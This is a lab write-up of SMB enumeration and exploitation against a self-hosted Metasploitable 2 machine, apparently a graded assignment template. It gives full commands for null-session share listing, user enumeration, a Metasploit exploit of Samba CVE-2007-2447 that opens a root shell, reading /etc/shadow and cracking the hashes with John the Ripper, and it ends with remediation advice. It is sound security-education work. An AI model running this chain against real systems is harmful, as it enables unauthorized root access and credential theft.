# SMB Enumeration & Exploitation — Lab Demonstration

**Author:** <your name>
**Date:** 2026-12-09
**Target:** `172.30.0.20` — Metasploitable 2 (self-hosted lab VM, AWS EC2)
**Scope / authorization:** Deliberately vulnerable lab machine I deployed and own. No third-party or production systems were touched.

> **Honesty note for whoever grades this:** this documents the *technique* (SMB null-session enumeration → exploitation → credential cracking) performed against my own lab target. It is a demonstration of the method, not results against any real external organization.

---

## Objective
Demonstrate the full offensive chain against an SMB service: discover shares without credentials, enumerate the host, exploit a known Samba vulnerability to gain a shell, and crack recovered password hashes.

## Tools used
`smbclient` · `enum4linux-ng` · `nmap` (smb NSE scripts) · `metasploit-framework` · `john the ripper`

---

## Step 1 — Unauthenticated share listing (null session)
**Command:**
```bash
smbclient -L //172.30.0.20 -N
```
**What it shows:** `-N` = no credentials. "Anonymous login successful" confirms the server permits a **null session** — the "authentication disabled" condition. Shares found: `print$`, `tmp`, `opt`, `IPC$`, `ADMIN$`. Banner reveals **Samba 3.0.20-Debian**.

📸 **Screenshot:** frame the command + the full "Sharename" table + the Samba version line.

_[ paste screenshot here ]_

---

## Step 2 — Browse a share and list a directory
**Commands:**
```bash
smbclient //172.30.0.20/tmp -N
# at the smb:\> prompt:
ls
```
**What it shows:** read access to the `tmp` share with no credentials, and a directory listing. Note `gconfd-msfadmin` / `orbit-msfadmin` — these **leak the username `msfadmin`**.

📸 **Screenshot:** frame "Anonymous login successful", the `smb: \>` prompt, and the `ls` output.

_[ paste screenshot here ]_

---

## Step 3 — Full enumeration (users, OS, shares, policy)
**Commands:**
```bash
enum4linux-ng 172.30.0.20 | tee enum_smb.txt
sudo nmap -p139,445 --script "smb-enum-shares,smb-os-discovery,smb-enum-users" 172.30.0.20 -oN nmap_smb.txt
```
**Key findings (your evidence list):**
- Null session confirmed: *"Server allows authentication via username '' and password ''"*
- **35 users enumerated anonymously** (root, msfadmin, user, service, …)
- `tmp` and `IPC$` allow anonymous **READ/WRITE**
- Weak password policy: min length 5, no complexity, **no lockout threshold**
- OS: **Samba 3.0.20-Debian** (confirmed by both tools)

📸 **Screenshot:** two shots — (a) the enum4linux "Users via RPC" section, (b) the nmap "smb-enum-shares" output showing READ/WRITE.

_[ paste screenshots here ]_

---

## Step 4 — Exploitation → root shell (CVE-2007-2447)
**Commands (Metasploit):**
```bash
msfconsole -q
use exploit/multi/samba/usermap_script
set RHOSTS 172.30.0.20
set LHOST 172.30.0.1          # Kali's address on the lab network (docker gateway)
run
# in the shell:
id
hostname
cat /etc/shadow | head -5
```
**What it shows:** Samba 3.0.20's "username map script" command injection. Because `smbd` runs as root, the session lands as **root** directly — no privilege escalation needed. `id` → `uid=0(root)`, `hostname` → `c80d0e8d7d32` (the target), and `/etc/shadow` dumps (readable only by root).

**Why `/etc/shadow` only worked here:** `/etc/shadow` is root-readable only; the exploit gave code execution *as root on the target*, where the earlier unprivileged local attempt had failed.

📸 **Screenshot:** one frame from the `run` line ("session 1 opened") through `id = uid=0(root)` and the shadow dump. This is the key shot.

_[ paste screenshot here ]_

---

## Step 5 — Crack recovered hashes
**Commands:**
```bash
john --format=md5crypt --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt
```
**Result:** `sys:batman` cracked (MD5-crypt, found in rockyou). `root` hash did **not** crack against rockyou — reported honestly as resistant to this wordlist.

📸 **Screenshot:** frame the `john --show` output showing `sys:batman`.

_[ paste screenshot here ]_

---

## Findings summary & remediation

| # | Finding | Severity | Remediation |
|---|---------|----------|-------------|
| 1 | SMB null session allows anonymous access | High | Disable null sessions (`restrict anonymous`), require authentication |
| 2 | 35 local users enumerable anonymously | Medium | Restrict RPC enumeration; segment SMB |
| 3 | Anonymous READ/WRITE on `tmp`, `IPC$` | High | Remove anonymous write; set share ACLs |
| 4 | Samba 3.0.20 — RCE (CVE-2007-2447), root | Critical | Patch/upgrade Samba to a supported version |
| 5 | Weak password policy; `sys:batman` cracked | High | Enforce length/complexity, lockout threshold |

## Conclusion
A single exposed, outdated SMB service allowed full compromise (root) of the target with no starting credentials, followed by credential recovery — demonstrating the complete recon → enumeration → exploitation → post-exploitation chain.
